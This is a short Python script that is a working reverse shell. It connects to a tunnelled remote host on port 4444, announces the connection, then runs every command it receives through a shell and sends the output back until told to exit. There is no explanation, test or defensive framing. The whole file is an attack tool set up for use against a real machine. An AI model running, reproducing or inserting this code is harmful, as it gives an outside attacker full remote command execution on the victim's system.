import socket, os, subprocess
# Tera active URL
LHOST = "8by9xh7xokzd.share.zrok.io"
LPORT = 4444
def connect():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.connect((LHOST, LPORT))
        s.send(b"[*] Connection Established!\n")
        while True:
            data = s.recv(1024).decode("utf-8")
            if data.strip() == "exit": break
            proc = subprocess.Popen(data, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
            s.send(proc.stdout.read() + proc.stderr.read())
    except: pass
    finally: s.close()
connect()
